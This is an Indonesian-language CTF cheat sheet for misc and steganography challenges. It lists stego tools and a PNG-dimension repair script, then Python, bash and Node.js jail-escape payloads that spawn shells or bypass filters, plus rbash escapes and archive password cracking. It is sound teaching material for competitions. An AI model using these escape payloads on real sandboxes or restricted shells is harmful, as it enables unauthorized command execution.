# Misc & Steganography

Tantangan campur aduk seperti scripting, jail/sandbox escape, teka-teki logika, atau menyembunyikan pesan di media.

## Alur soal

```
Tentukan jenis (stego / jail / scripting / puzzle) ──► Triage cepat ──► Teknik dasar → lanjut ──► Flag
```

## Sinyal dari soal → jenis

| Yang diberikan | Jenis |
|----------------|-------|
| Gambar/audio/video tanpa konteks lain | stego |
| Service yang mengeksekusi input dengan blacklist | jail (Python/bash/JS) |
| Service yang memberi soal bertubi-tubi dengan timer | scripting / PPC |
| Teks aneh / simbol / kode tidak dikenal | esoteric language, cipher, encoding |
| Arsip berlapis/berpassword | arsip |
| QR/barcode rusak | rekonstruksi QR |

---

## Stego

### Level 1: Dasar
```bash
file x; exiftool x; strings -n 6 x | grep -i flag; binwalk x
zsteg -a img.png                         # PNG/BMP: LSB semua kombinasi
steghide extract -sf img.jpg -p ""       # JPEG/WAV tanpa password
zbarimg qr.png
```
- Data di akhir file (setelah `IEND` / `FF D9`).
- Bit plane: buka di stegsolve, geser per plane (flag sering di bit 0 satu channel).

### Level 2: Menengah
- **Password steghide:** `stegseek img.jpg rockyou.txt`.
- **Dimensi PNG dipotong:** CRC IHDR tidak cocok → brute tinggi asli:
  ```python
  import zlib, struct
  d = bytearray(open('img.png','rb').read())
  crc = struct.unpack('>I', d[29:33])[0]
  for h in range(1, 4000):
      d[20:24] = struct.pack('>I', h)
      if zlib.crc32(d[12:29]) & 0xffffffff == crc:
          open('fixed.png','wb').write(d); print(h); break
  ```
- **Audio:** spektrogram (Audacity/Sonic Visualiser) untuk teks/gambar; DTMF (`multimon-ng -a DTMF`); SSTV (`qsstv`, RX-SSTV); Morse; LSB WAV (`WavSteg`, `stegolsb`).
- **Dua gambar mirip:** XOR/subtract (stegsolve Image Combiner, `compare a.png b.png diff.png`).
- **Teks:** whitespace (`stegsnow`), zero-width characters (decoder zwsp), homoglyph.
- **GIF:** pisahkan frame (`convert x.gif frame_%03d.png`), cek delay antar frame.
- **Palet warna:** PNG indexed dengan palet yang disamarkan → ubah palet.

### Level 3: Lanjut
- LSB dengan urutan custom (kolom dulu, channel tertentu, bit tertentu) → tulis ekstraktor sendiri dengan Pillow/numpy.
- JPEG domain DCT: F5, OutGuess, JSteg (`stegdetect`, `jsteg reveal`).
- Video: ekstrak frame (`ffmpeg -i v.mp4 f_%04d.png`), cek subtitle/stream tambahan (`ffprobe`).
- Stego di dokumen: font tersembunyi, objek di luar halaman PDF, teks putih.

---

## Jail / sandbox escape

### Level 1: Dasar
```python
__import__('os').system('sh')
breakpoint()          # masuk pdb → import os
help()                # lalu ketik "os", di pager ketik "!sh"
open('/flag').read()
```
Bash: `cat /flag*`, `$(<flag)`.

### Level 2: Menengah
- **Python, builtins dihapus:** akses lewat object graph:
  ```python
  ().__class__.__base__.__subclasses__()
  [c for c in ().__class__.__base__.__subclasses__() if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('sh')
  ```
- **Bypass blacklist string:** `'o'+'s'`, `chr(111)`, `getattr(x, 'sy'+'stem')`, `'\x6f\x73'`.
- **Bash:** spasi → `${IFS}`, `{cat,/flag}`, `<`; kata terlarang → `c''at`, `c\at`, `/???/c?t /fl*`, `$(printf '\x63\x61\x74')`.
- **rbash:** `vi` → `:!sh`, `awk 'BEGIN{system("sh")}'`, `less` → `!sh`; lihat GTFOBins.

### Level 3: Lanjut
- Unicode NFKC: `ｅｖａｌ` dinormalisasi Python jadi `eval`.
- Tanpa huruf/angka: bangun nilai dari `[]==[]` (True), `().__class__`, f-string, `chr` dari operasi aritmetika.
- Audit hook / AST filter: cari node yang tidak diperiksa (decorator, lambda default arg, `match`), atau objek yang membocorkan frame (`gi_frame`, `tb_frame.f_back.f_globals`).
- Node.js `vm`: `this.constructor.constructor('return process')()`.
- Batas panjang input: chaining eksekusi bertahap, `exec(input())`.

---

## Scripting / PPC

```python
from pwn import *
io = remote('host', 1337)
while True:
    line = io.recvline_contains(b'=').decode()
    expr = line.split('=')[0]
    io.sendline(str(eval(expr)).encode())   # eval hanya untuk string dari server soal yang sudah diperiksa formatnya
```
- Maze/game: BFS/DFS. Puzzle logika (sudoku, nonogram, kakuro): z3.
- Esoteric language: Brainfuck, Malbolge, Piet (gambar), Whitespace, JSFuck, Ook! → dcode.fr / tio.run.

## Arsip
- Bersarang → skrip rekursif (`zipfile`, `tarfile`, `py7zr`).
- Password → `zip2john`/`rar2john` + `john`; nama file berikutnya sering jadi password.
- ZipCrypto + sebagian plaintext diketahui (header PNG 12+ byte) → `bkcrack`.

## QR rusak
- Perbaiki finder pattern, gunakan QRazyBox untuk mengisi modul manual dan membaca format info/error correction.

---

## Jalan buntu? Cek yang sering terlewat

- Sudah coba semua channel & bit di zsteg (`-a`) dan urutan `lsb`/`msb`?
- Password stego ada di metadata, nama file, atau deskripsi soal?
- Spektrogram dengan skala log / rentang frekuensi tinggi?
- Jail: pesan error membocorkan source/filter?

## Tool

zsteg, stegsolve, steghide, stegseek, binwalk, exiftool, Audacity, Sonic Visualiser, multimon-ng, qsstv, zbarimg, QRazyBox, bkcrack, CyberChef, dcode.fr, GTFOBins.
